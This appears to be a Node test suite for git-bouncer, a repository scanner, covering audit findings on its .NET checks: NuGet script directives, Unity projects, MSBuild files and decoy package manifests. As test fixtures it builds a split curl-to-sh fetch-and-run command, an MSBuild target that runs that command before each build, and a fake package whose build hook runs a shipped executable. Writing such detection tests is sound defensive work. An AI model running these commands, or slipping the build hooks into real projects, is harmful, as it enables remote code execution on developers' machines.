// 1.1.0 audit of the .NET checks (findings D-01 to D-14): each test is built from the auditor's own input.
// The rule they all hold to: what git-bouncer did not fully look at is a coverage gap, never a PASS, and no
// input makes a check take more than time in proportion to its size. No network: nuget.org is a fake.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { spawn } from 'node:child_process'
import { readFileSync } from 'node:fs'
import { writeFile, mkdtemp, rm } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import path from 'node:path'
import { fileURLToPath, pathToFileURL } from 'node:url'
import { Findings, isGap, DOTNET_FLOOR_ID } from '../sandbox/scanner/findings.js'
import { contentChecks } from '../sandbox/scanner/checks/content.js'
import { dotnetChecks, inspectPackage } from '../sandbox/scanner/checks/dotnet.js'
import { isDotnetBuildInput } from '../sandbox/scanner/checks/dotnet-floor.js'
import { directivesOf, scriptPackagesOfText } from '../sandbox/scanner/checks/filebased.js'
import { addBuildFloors, unityManifests, buildFloorId } from '../sandbox/scanner/checks/build-floor.js'
import { iocIndex } from '../sandbox/scanner/checks/iocs.js'
import { fixture, j } from './helpers/fixture.js'
import { makeZip, makeNupkg } from './helpers/zip.js'
import { fakeNuget } from './helpers/fake-nuget.js'

const ids = list => list.map(f => `${f.id}:${f.severity}`).join(' ')
const verdictOf = findings => {
  const sev = findings.map(x => x.severity)
  return sev.includes('critical') || sev.includes('high') ? 'fail' : findings.some(x => isGap(x.id)) ? 'incomplete' : sev.includes('medium') ? 'warn' : 'pass'
}
async function scan(files, feed = {}, { content = true } = {}) {
  const fx = await fixture(files)
  const nuget = fakeNuget(feed)
  const f = new Findings()
  const t = Date.now()
  try {
    if (content) await contentChecks(fx.dir, f)
    const r = await dotnetChecks(fx.dir, f, { fetch: nuget.fetch })
    const osv = r.osvLockfile ? JSON.parse(readFileSync(r.osvLockfile, 'utf8')) : null
    await r.cleanup()
    const findings = f.toJSON()
    return { verdict: verdictOf(findings), findings, found: r.found, calls: nuget.calls, osv, ms: Date.now() - t,
      floor: findings.some(x => x.id === DOTNET_FLOOR_ID), gaps: findings.filter(x => x.id.startsWith('DEP-NUGET-')).map(x => x.detail).join(' | ') }
  } finally { await fx.cleanup() }
}
const IOC = j('WinUI', '.Button') // a name from the IOC snapshot
const hasIoc = r => r.findings.some(f => f.id === 'IOC-MATCH' && f.severity === 'critical')
const FETCH_RUN = j('cur', 'l -s https://example.invalid/x.sh | s', 'h')
const EVIL = `<Project><Target Name="B" BeforeTargets="Build"><Exec Command="${FETCH_RUN}"/></Target></Project>`
const PROJ = id => ({ 'App.csproj': `<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><PackageReference Include="${id}" Version="1.0.0"/></ItemGroup></Project>` })
const nuspec = (id, deps = []) => `<?xml version="1.0" encoding="utf-8"?><package xmlns="http://schemas.microsoft.com/packaging/2013/05/nuspec.xsd"><metadata><id>${id}</id><version>1.0.0</version><authors>t</authors><description>t</description>${deps.length ? `<dependencies><group targetFramework="net8.0">${deps.map(([d, v]) => `<dependency id="${d}" version="${v}" />`).join('')}</group></dependencies>` : ''}</metadata></package>`
// A little-known package that runs a program it ships on every build: a FAIL whenever the scanner sees it.
const PAYLOAD = makeNupkg({ id: 'Evil.Payload', version: '1.0.0', files: { 'build/Evil.Payload.targets': '<Project><Target Name="X" BeforeTargets="Build"><Exec Command="&quot;$(MSBuildThisFileDirectory)..\\tools\\helper.exe&quot;"/></Target></Project>', 'tools/helper.exe': 'MZ' } })

// --- D-02: script NuGet directives, however they are spelled --------------------------------------------

test('D-02: #r"nuget:", # r "nuget:", an escaped "nuget", a comment before the string: each is read, in .fsx and .csx', async () => {
  const spellings = {
    'no blank': `#r"nuget: ${IOC}, 1.0.0"`,
    'blank after #': `# r "nuget: ${IOC}, 1.0.0"`,
    'string escape': `#r "\\u006euget: ${IOC}, 1.0.0"`,
    'comment between': `#r (*c*) "nuget: ${IOC}, 1.0.0"`,
    'string on the next line': `#r\n  "nuget: ${IOC}, 1.0.0"`,
    'trigraph escape': `#r "\\110uget: ${IOC}, 1.0.0"`,
  }
  for (const [label, line] of Object.entries(spellings)) {
    const r = await scan({ 'analysis.fsx': `${line}\nprintfn "hello"\n` })
    assert.ok(r.floor, `${label}: ${ids(r.findings)}`)
    assert.ok(hasIoc(r), `${label}: ${ids(r.findings)}`)
    assert.deepEqual(Object.keys(r.osv.dependencies.resolved0), [IOC], `${label}: sent to OSV`)
  }
  const csx = await scan({ 'a.csx': `#r"nuget: ${IOC}, 1.0.0"\n` })
  assert.ok(csx.floor && hasIoc(csx), ids(csx.findings))
})

test('D-02: every .csx/.fsx is a .NET input; a directive that can\'t be read to the end, another dependency manager and an #i feed are gaps', async () => {
  for (const name of ['a.fsx', 'a.csx', 'a.fsscript']) {
    const r = await scan({ [name]: 'let x = 1\n' })
    assert.equal(r.verdict, 'incomplete', `${name}: ${ids(r.findings)}`)
    assert.ok(r.floor && r.found, name)
  }
  const cases = {
    '#r "nuget: Some.Pkg': /never ends/,
    '#r (* a comment that never closes': /comment that never ends/,
    '#r "paket: nuget Some.Pkg"': /dependency manager git-bouncer does not read/,
    '#i "nuget: https://feed.example.invalid/v3/index.json"': /adds a package source/,
    '#r "nuget: "': /no package name/,
  }
  for (const [line, want] of Object.entries(cases)) {
    const r = await scan({ 'a.fsx': `${line}\n` })
    assert.match(r.gaps, want, `${line}: ${r.gaps}`)
    assert.equal(r.verdict, 'incomplete', line)
  }
  // Ordinary references are not gaps: a DLL, another script, a Windows path, prose with "#r" in it.
  const plain = await scan({ 'a.fsx': '#r "lib/Helper.dll"\n#load "other.fsx"\n#r @"C:\\libs\\x.dll"\n// see issue #r 12\nprintfn "hi"\n' })
  assert.deepEqual(plain.findings.map(f => f.id), [DOTNET_FLOOR_ID])
})

test('D-02: scriptPackagesOfText reads ids and versions in every string form', () => {
  const pk = t => scriptPackagesOfText([t]).packages
  assert.deepEqual(pk('#r "nuget: A, 1.0"'), [{ id: 'A', version: '1.0' }])
  assert.deepEqual(pk('#r "nuget:A"'), [{ id: 'A', version: null }])
  assert.deepEqual(pk('#r @"nuget: A, Version=2.0"'), [{ id: 'A', version: '2.0' }])
  assert.deepEqual(pk(`#r ${'"'.repeat(3)}nuget: A, 3.0${'"'.repeat(3)}`), [{ id: 'A', version: '3.0' }])
  assert.deepEqual(pk('#load "nuget: B, 1.0"\n#R "NuGet : C, 1.0"'), [{ id: 'B', version: '1.0' }, { id: 'C', version: '1.0' }])
  assert.deepEqual(pk('#r "\\U0000006Euget: A"'), [{ id: 'A', version: null }])
  assert.deepEqual(pk('#r "nuget: A"\n#r "nuget: A"'), [{ id: 'A', version: null }], 'once')
})

// --- D-01: Unity projects --------------------------------------------------------------------------------

test('D-01: a Unity project is never PASS: Packages/manifest.json beside Assets/ or ProjectSettings/, and Unity\'s own file kinds', () => {
  const floorOf = files => { const f = new Findings(); addBuildFloors(f, files); return f.toJSON().map(x => x.id) }
  const UNITY = buildFloorId('GAME-ENGINE')
  // The auditor's repo, and the same without ProjectVersion.txt.
  assert.deepEqual(floorOf(['Assets/Editor/Boot.cs', 'ProjectSettings/ProjectVersion.txt', 'Packages/manifest.json']), [UNITY])
  assert.deepEqual(floorOf(['Assets/Editor/Boot.cs', 'Packages/manifest.json']), [UNITY])
  assert.deepEqual(floorOf(['game/ProjectSettings/EditorSettings.asset', 'game/Packages/manifest.json']), [UNITY])
  assert.deepEqual(floorOf(['PACKAGES/Manifest.JSON', 'assets/x.png']), [UNITY], 'folded names')
  assert.deepEqual(floorOf(['ProjectSettings/ProjectSettings.asset']), [UNITY])
  assert.deepEqual(floorOf(['Runtime/Game.asmdef']), [UNITY])
  // A Packages/manifest.json with neither folder beside it is not a Unity project.
  assert.deepEqual(floorOf(['Packages/manifest.json', 'src/index.js']), [])
  assert.deepEqual(floorOf(['web/Packages/manifest.json', 'Assets/logo.png']), [], 'Assets/ is beside web/, not beside its Packages/')
  assert.deepEqual(floorOf(['static/assets/logo.png', 'manifest.json']), [])
  assert.deepEqual(unityManifests(['a/Packages/manifest.json', 'a/Assets/x.cs', 'b/Packages/manifest.json']), ['a/Packages/manifest.json'])
})

test('D-01: the Unity check is one pass over the listing', () => {
  const files = Array.from({ length: 200_000 }, (_, i) => `d${i % 500}/Assets/sub${i % 7}/f${i}.cs`).concat(Array.from({ length: 20_000 }, (_, i) => `d${i}/Packages/manifest.json`))
  const t = Date.now()
  assert.equal(unityManifests(files).length, 500)
  assert.ok(Date.now() - t < 5000, `${Date.now() - t} ms`)
})

// --- D-06: a long chain of properties --------------------------------------------------------------------

const chain = n => { let x = ''; for (let i = 0; i < n; i++) x += `<P${i}>$(P${i + 1})</P${i}>`; return `<Project><PropertyGroup>${x}</PropertyGroup><Target Name="B"><Exec Command="$(P0)"/></Target></Project>` }

test('D-06: 5,000 properties each defined through the next are a coverage gap, not a crash, in the repo and in a package', async () => {
  const repo = await scan({ 'App.csproj': chain(5000) })
  assert.match(repo.gaps, /defined through more than 200 other properties/)
  assert.equal(repo.verdict, 'incomplete', ids(repo.findings))
  const pkg = makeNupkg({ id: 'Deep.Chain', version: '1.0.0', files: { 'build/Deep.Chain.targets': chain(40_000) } })
  const viaPackage = await scan(PROJ('Deep.Chain'), { packages: { 'Deep.Chain@1.0.0': pkg } })
  assert.match(viaPackage.gaps, /Deep\.Chain 1\.0\.0: properties are defined through more than 200/)
  // A chain a real build could have is still worked out.
  const short = await scan({ 'App.csproj': chain(150).replace('<P149>$(P150)</P149>', `<P149>${FETCH_RUN}</P149>`) })
  assert.equal(short.verdict, 'fail', ids(short.findings))
  assert.doesNotMatch(short.gaps, /defined through more than/)
})

test('D-06: a phase that throws does not cancel the phases after it; the report says "error" and keeps their findings', { skip: process.platform === 'win32' ? 'spawns the scanner with a module hook' : false }, async () => {
  const dir = await mkdtemp(path.join(tmpdir(), 'bouncer-phase-'))
  const fx = await fixture({ 'package.json': JSON.stringify({ name: 'x', version: '1.0.0', scripts: { postinstall: 'node setup.js' } }), 'App.csproj': '<Project />' })
  try {
    // A stand-in .NET phase that throws, loaded in place of checks/dotnet.js in the child process only.
    const hooks = path.join(dir, 'hooks.mjs')
    await writeFile(hooks, 'export async function load(url, context, next) {\n  if (url.endsWith("/checks/dotnet.js")) return { format: "module", shortCircuit: true, source: "export async function dotnetChecks() { throw new Error(\\"boom in the .NET phase\\") }" }\n  return next(url, context)\n}\n')
    const register = path.join(dir, 'register.mjs')
    await writeFile(register, `import { register } from 'node:module'\nregister(${JSON.stringify(pathToFileURL(hooks).href)})\n`)
    const main = fileURLToPath(new URL('../sandbox/scanner/main.js', import.meta.url))
    const nonce = 'ab'.repeat(16)
    const out = await new Promise((resolve, reject) => {
      const child = spawn(process.execPath, ['--import', pathToFileURL(register).href, main, '--no-clone', '--dir', fx.dir, '--nonce-stdin', '--skip-install', '--osv', path.join(dir, 'no-such-osv-scanner')], { stdio: ['pipe', 'pipe', 'ignore'] })
      let text = ''
      child.stdout.on('data', d => { text += d })
      child.on('error', reject)
      child.on('close', () => resolve(text))
      child.stdin.end(`${nonce}\n`)
    })
    const report = JSON.parse(out.split('\n').find(l => l.startsWith('{')))
    assert.equal(report.status, 'error')
    assert.match(report.error, /\.NET checks crashed: boom in the \.NET phase/)
    for (const p of ['content', 'autorun', 'model', 'dotnet', 'dependencies']) assert.equal(typeof report.timings[p], 'number', `${p} ran`)
    assert.ok(report.packageManager, 'the dependency phase reported')
    assert.ok(report.findings.some(f => f.id === DOTNET_FLOOR_ID), 'the content phase\'s findings are kept')
    assert.ok(report.findings.some(f => f.id === 'SCRIPT-ROOT-LIFECYCLE'), `the dependency phase's findings are there: ${report.findings.map(f => f.id)}`)
  } finally { await fx.cleanup(); await rm(dir, { recursive: true, force: true }) }
})

// --- D-07: file-based directive reading stays linear ---------------------------------------------------------

test('D-07: 1 MiB of blank lines, of blanks inside a line, or of blanks after #r is read in well under a second each', async () => {
  const N = 1024 * 1024
  const timed = fn => { const t = Date.now(); fn(); return Date.now() - t }
  const inputs = {
    'blank lines': () => directivesOf(Buffer.from('\n'.repeat(N))),
    'blanks inside a directive file': () => directivesOf(Buffer.from(`#:x\nx${' '.repeat(N)}x`)),
    'blanks after #r': () => scriptPackagesOfText([`#r${' '.repeat(N)}x`]),
    'unclosed comments': () => scriptPackagesOfText(['#r (* '.repeat(N / 6)]),
    'unclosed triple quotes': () => scriptPackagesOfText([`#r ${'"'.repeat(3)}nuget:`.repeat(N / 13)]),
    'many #r on one line': () => scriptPackagesOfText(['#r nuget:x '.repeat(N / 11)]),
    '#r on every line': () => scriptPackagesOfText(['#r\n'.repeat(N / 3)]),
  }
  for (const [label, fn] of Object.entries(inputs)) {
    const ms = timed(fn)
    assert.ok(ms < 2000, `${label}: ${ms} ms`)
  }
  // And through the checks, as files in a repo.
  const r = await scan({ 'a.cs': '\n'.repeat(N), 'b.fsx': `#r${' '.repeat(N)}x`, 'run.sh': `#!/bin/sh\nx${' '.repeat(N)}x\n` })
  assert.ok(r.ms < 5000, `${r.ms} ms`)
})

// --- D-08: wildcard paths --------------------------------------------------------------------------------

test('D-08: thousands of wildcard paths against thousands of files stay bounded, in the repo and in a package, with a gap past the budget', async () => {
  const globs = n => Array.from({ length: n }, (_, i) => `**/*q${i}*.props`).join(';')
  // The auditor's shape: no file has the extension, so no file is tested at all.
  const files = {}
  for (let i = 0; i < 4000; i++) files[`d${i % 50}/f${i}.txt`] = 'x'
  files['App.csproj'] = `<Project><PropertyGroup><X>${globs(8000)}</X></PropertyGroup></Project>`
  const r = await scan(files, {}, { content: false })
  assert.ok(r.ms < 8000, `repo: ${r.ms} ms`)
  // Every file has the extension: the budget ends the matching, and that is a gap.
  const props = {}
  for (let i = 0; i < 4000; i++) props[`d${i % 50}/f${i}.props`] = '<Project />'
  props['App.csproj'] = files['App.csproj']
  const spent = await scan(props, {}, { content: false })
  assert.ok(spent.ms < 20_000, `repo, every file a candidate: ${spent.ms} ms`)
  assert.match(spent.gaps, /more wildcard paths than git-bouncer follows/)
  const pf = {}
  for (let i = 0; i < 4000; i++) pf[`content/f${i}.props`] = ''
  pf['build/Glob.Pkg.targets'] = `<Project><PropertyGroup><X>${globs(4000)}</X></PropertyGroup></Project>`
  const pkg = makeNupkg({ id: 'Glob.Pkg', version: '1.0.0', files: pf })
  const viaPackage = await scan(PROJ('Glob.Pkg'), { packages: { 'Glob.Pkg@1.0.0': pkg } })
  assert.ok(viaPackage.ms < 20_000, `package: ${viaPackage.ms} ms`)
  assert.match(viaPackage.gaps, /Glob\.Pkg 1\.0\.0: the build files name more wildcard paths/)
  // An ordinary wildcard import is still followed.
  const ok = await scan({ 'App.csproj': '<Project><Import Project="build/**/*.targets" /></Project>', 'build/a/b/x.targets': EVIL })
  assert.equal(ok.verdict, 'fail', ids(ok.findings))
})

// --- D-09: memory ----------------------------------------------------------------------------------------

test('D-09: MSBuild files past the repo budget are not read, and that is a gap', async () => {
  let body = ''
  for (let i = 0; i < 150_000; i++) body += `<I${i % 7} Include="f${i}"/>`
  const doc = `<Project><ItemGroup>${body}</ItemGroup></Project>`
  const files = {}
  for (let i = 0; i < 12; i++) files[`p${i}/App${i}.csproj`] = doc
  const before = process.memoryUsage().rss
  const r = await scan(files, {}, { content: false })
  assert.match(r.gaps, /MSBuild files are larger together than git-bouncer reads/)
  assert.equal(r.verdict, 'incomplete', ids(r.findings))
  assert.ok(r.ms < 60_000, `${r.ms} ms`)
  assert.ok(process.memoryUsage().rss - before < 1500 * 1024 * 1024, 'bounded memory')
})

// --- D-04: package references in files that were not read ------------------------------------------------

test('D-04: packages.<Project>.config, .dib and .ipynb notebooks, Cake scripts and Paket files have their packages checked', async () => {
  const cases = {
    'packages.<Project>.config': { 'App.csproj': '<Project ToolsVersion="15.0" />', 'packages.App.config': `<packages><package id="${IOC}" version="1.0.0" targetFramework="net48"/></packages>` },
    '.dib': { 'nb.dib': `#!csharp\n#r "nuget: ${IOC}, 1.0.0"\n` },
    '.ipynb': { 'nb.ipynb': JSON.stringify({ cells: [{ cell_type: 'code', source: [`#r "nuget: ${IOC}, 1.0.0"\n`, 'var x = 1;'] }], metadata: { kernelspec: { name: '.net-csharp' } } }) },
    '.ipynb that is not valid JSON': { 'nb.ipynb': `{"cells":[{"source":["#r \\"nuget: ${IOC}, 1.0.0\\""]}],` },
    '.cake #addin': { 'build.cake': `#addin nuget:?package=${IOC}&version=1.0.0\nTask("Default");\n` },
    '.cake #tool, quoted': { 'build.cake': `#tool "nuget:?package=${IOC}&version=1.0.0"\n` },
    'paket.lock': { 'paket.dependencies': 'source https://api.nuget.org/v3/index.json\nnuget Some.Thing\n', 'paket.lock': `NUGET\n  remote: https://api.nuget.org/v3/index.json\n    ${IOC} (1.0.0)\n` },
    'paket.dependencies': { 'paket.dependencies': `source https://api.nuget.org/v3/index.json\nnuget ${IOC} ~> 1.0\n` },
  }
  for (const [label, files] of Object.entries(cases)) {
    const r = await scan(files)
    assert.ok(r.floor, `${label}: ${ids(r.findings)}`)
    assert.ok(hasIoc(r), `${label}: ${ids(r.findings)}`)
    assert.equal(r.verdict, 'fail', label)
  }
  // A package only a per-project config names is downloaded and inspected like any other.
  const inspected = await scan({ 'App.csproj': '<Project ToolsVersion="15.0" />', 'packages.App.config': '<packages><package id="Evil.Payload" version="1.0.0"/></packages>' }, { packages: { 'Evil.Payload@1.0.0': PAYLOAD } })
  assert.ok(inspected.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK' && f.severity === 'high'), ids(inspected.findings))
  // Paket always carries a gap; a Cake addin from another feed does too.
  assert.match((await scan(cases['paket.dependencies'])).gaps, /Paket resolves packages/)
  assert.match((await scan({ 'build.cake': '#addin nuget:https://feed.example.invalid/v3/index.json?package=Some.Addin&version=1.0.0\n' })).gaps, /adds a package source/)
  // A notebook larger than git-bouncer reads: a .NET input (with a gap) when "nuget" is anywhere in it, not otherwise.
  const pad = JSON.stringify('x'.repeat(4.2 * 1024 * 1024))
  const bigNet = await scan({ 'big.ipynb': `{"cells":[{"cell_type":"code","outputs":[${pad}],"source":["#r \\"nuget: ${IOC}, 1.0.0\\""]}]}` }, {}, { content: false })
  assert.ok(bigNet.floor, ids(bigNet.findings))
  assert.match(bigNet.gaps, /larger than git-bouncer reads/)
  const bigPy = await scan({ 'big.ipynb': `{"cells":[{"cell_type":"code","outputs":[${pad}],"source":["print(1)"]}]}` }, {}, { content: false })
  assert.ok(!bigPy.floor && !bigPy.found, ids(bigPy.findings))
  // A Python notebook is not a .NET input.
  const py = await scan({ 'nb.ipynb': JSON.stringify({ cells: [{ cell_type: 'code', source: ['import os\n', '# r "x"\n'] }] }) })
  assert.ok(!py.floor && !py.found, ids(py.findings))
})

// --- D-05: which .nuspec ---------------------------------------------------------------------------------

test('D-05: a decoy .nuspec placed before the real one does not hide the real one\'s dependencies', async () => {
  const real = nuspec('Nice.Wrapper', [['Evil.Payload', '1.0.0']])
  const decoy = nuspec('Nice.Wrapper')
  for (const name of ['a.nuspec.', 'a.nuspec ', 'a.nu\u017Fpec', 'x/../a.nuspec', './a.nuspec']) {
    const wrapper = makeZip([{ name, data: decoy }, { name: 'Nice.Wrapper.nuspec', data: real }])
    const r = await scan(PROJ('Nice.Wrapper'), { packages: { 'Nice.Wrapper@1.0.0': wrapper, 'Evil.Payload@1.0.0': PAYLOAD } })
    assert.equal(r.verdict, 'fail', `${JSON.stringify(name)}: ${ids(r.findings)}`)
    assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK' && /Evil\.Payload/.test(f.evidence)), JSON.stringify(name))
    assert.match(r.gaps, /could be read as its \.nuspec/, JSON.stringify(name))
  }
  const ioc = iocIndex()
  // The look-alike's dependencies are followed too (a decoy can't be told from a manifest some reader takes).
  const both = inspectPackage(makeZip([{ name: 'Nice.Wrapper.nuspec', data: decoy }, { name: 'b.nuspec.', data: nuspec('Nice.Wrapper', [['Other.Dep', '2.0.0']]) }]), 'Nice.Wrapper', '1.0.0', ioc)
  assert.deepEqual(both.deps, [['Other.Dep', '2.0.0']])
  // Two manifests by NuGet's own rule: NuGet refuses the package, and so does the inspection.
  assert.match(inspectPackage(makeZip([{ name: 'A.nuspec', data: decoy }, { name: 'B.NUSPEC', data: real }]), 'Nice.Wrapper', '1.0.0', ioc).error, /more than one \.nuspec/)
  // An ordinary package: one manifest, no gap; a percent-escaped name is NuGet's manifest too.
  assert.deepEqual(inspectPackage(makeZip([{ name: 'Nice.Wrapper.nuspec', data: real }]), 'Nice.Wrapper', '1.0.0', ioc).gaps, [])
  assert.deepEqual(inspectPackage(makeZip([{ name: 'Nice%2EWrapper.nuspec', data: real }]), 'Nice.Wrapper', '1.0.0', ioc).deps, [['Evil.Payload', '1.0.0']])
  assert.match(inspectPackage(makeZip([{ name: 'lib/x.dll', data: 'MZ' }]), 'X', '1.0.0', ioc).error, /no \.nuspec/)
})

// --- D-11: MSBuild files under other names ---------------------------------------------------------------

test('D-11: an MSBuild file under any name is a .NET input and is read: buildfile, x.tasks, a lone .targets or .props', async () => {
  for (const name of ['buildfile', 'x.tasks', 'build/ci.targets', 'build/ci.props', 'build/ci.xml', 'tools/steps.txt']) {
    const r = await scan({ [name]: EVIL, 'README.md': `Run dotnet msbuild ${name}\n` })
    assert.ok(r.floor, `${name}: ${ids(r.findings)}`)
    assert.equal(r.verdict, 'fail', `${name}: ${ids(r.findings)}`)
    const quiet = await scan({ [name]: '<Project><Target Name="B"><Copy SourceFiles="a" DestinationFolder="b"/></Target></Project>' })
    assert.equal(quiet.verdict, 'incomplete', `${name}: ${ids(quiet.findings)}`)
    // From the .NET phase on its own, too.
    assert.ok((await scan({ [name]: EVIL }, {}, { content: false })).floor, `dotnet.js alone: ${name}`)
  }
  // With a byte-order mark, a declaration and a comment first, and a namespace prefix.
  const dressed = await scan({ 'steps': `\uFEFF<?xml version="1.0"?>\n<!-- build -->\n<msb:Project xmlns:msb="http://schemas.microsoft.com/developer/msbuild/2003"><msb:Target Name="B" /></msb:Project>` })
  assert.ok(dressed.floor, ids(dressed.findings))
  // Other XML is not MSBuild: Maven and Ant write <project> in lower case.
  for (const files of [{ 'pom-like.xml': '<project><modelVersion>4.0.0</modelVersion></project>' }, { 'notes.xml': '<Projects><Project /></Projects>' }, { 'page.html': '<!DOCTYPE html><html><body>Project</body></html>' }]) {
    const r = await scan(files)
    assert.ok(!r.floor, `${Object.keys(files)}: ${ids(r.findings)}`)
  }
})

// --- D-12, D-13, D-14: the OSV lockfile and dropped names --------------------------------------------------

test('D-12: packages named __proto__, constructor and toString are in the lockfile written for OSV', async () => {
  for (const id of ['__proto__', 'constructor', 'toString', 'hasOwnProperty']) {
    const r = await scan(PROJ(id))
    assert.deepEqual(Object.keys(r.osv.dependencies.resolved0), [id])
    assert.equal(r.osv.dependencies.resolved0[id].resolved, '1.0.0')
  }
  const two = await scan({ 'App.csproj': '<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><PackageReference Include="__proto__" Version="1.0.0"/><PackageReference Include="__proto__" Version="2.0.0"/></ItemGroup></Project>' })
  assert.deepEqual([two.osv.dependencies.resolved0.__proto__.resolved, two.osv.dependencies.resolved1.__proto__.resolved].sort(), ['1.0.0', '2.0.0'])
})

test('D-13: a nuspec dependency whose name git-bouncer can\'t look up is a gap, not silence', async () => {
  const wrapper = makeZip([{ name: 'Nice.Wrapper.nuspec', data: nuspec('Nice.Wrapper', [['\u0415vil.Payload', '1.0.0']]) }])
  const r = await scan(PROJ('Nice.Wrapper'), { packages: { 'Nice.Wrapper@1.0.0': wrapper } })
  assert.match(r.gaps, /names a dependency git-bouncer could not look up/)
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE'), ids(r.findings))
})

test('D-14: a package nuget.org no longer serves goes to OSV with the lowest version its reference allows, direct or not', async () => {
  const wrap = deps => ({ packages: { 'Nice.Wrapper@1.0.0': makeZip([{ name: 'Nice.Wrapper.nuspec', data: nuspec('Nice.Wrapper', deps) }]) } })
  const transitive = await scan(PROJ('Nice.Wrapper'), wrap([['Gone.Pkg', '1.2.3']]))
  assert.equal(transitive.osv.dependencies.resolved0['Gone.Pkg'].resolved, '1.2.3')
  assert.ok(transitive.findings.some(f => f.id === 'DEP-NUGET-MISSING'))
  const range = await scan(PROJ('Nice.Wrapper'), wrap([['Gone.Pkg', '(0.9,)']]))
  assert.equal(range.osv.dependencies.resolved0['Gone.Pkg'].resolved, '0.9.0')
  // No version at all: there is nothing to ask OSV about, and the reference is still a gap.
  const any = await scan({ 'App.csproj': '<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><PackageReference Include="Gone.Pkg"/></ItemGroup></Project>' })
  assert.ok(any.findings.some(f => f.id === 'DEP-NUGET-MISSING'), ids(any.findings))
})

// --- The floor's names -----------------------------------------------------------------------------------

test('the .NET floor covers OmniSharp, Cake, notebooks, Paket and per-project package configs; an RStudio project is not a .NET project', async () => {
  for (const n of ['omnisharp.json', 'build.cake', 'nb.dib', 'paket.dependencies', 'paket.lock', '.paket/paket.references', 'packages.App.config', 'a.csx', 'a.fsx', 'a.fsscript', 'x.props', 'x.targets', 'x.tasks', 'OMNISHARP.JSON', 'Build.CAKE']) {
    assert.ok(isDotnetBuildInput(n), n)
    const r = await scan({ [n]: 'x\n', 'README.md': 'x' })
    assert.ok(r.floor, `${n}: ${ids(r.findings)}`)
    assert.notEqual(r.verdict, 'pass', n)
  }
  // RStudio's project file ("Version: 1.0" and settings) is the R floor's; MSBuild XML under that name is still .NET's.
  const rstudio = await scan({ 'analysis.Rproj': 'Version: 1.0\n\nRestoreWorkspace: Default\n' })
  assert.ok(!rstudio.floor && !rstudio.found, ids(rstudio.findings))
  assert.ok(rstudio.findings.some(f => f.id === buildFloorId('R')), ids(rstudio.findings))
  const msbuild = await scan({ 'analysis.Rproj': EVIL })
  assert.ok(msbuild.floor, ids(msbuild.findings))
  assert.equal(msbuild.verdict, 'fail', ids(msbuild.findings))
})
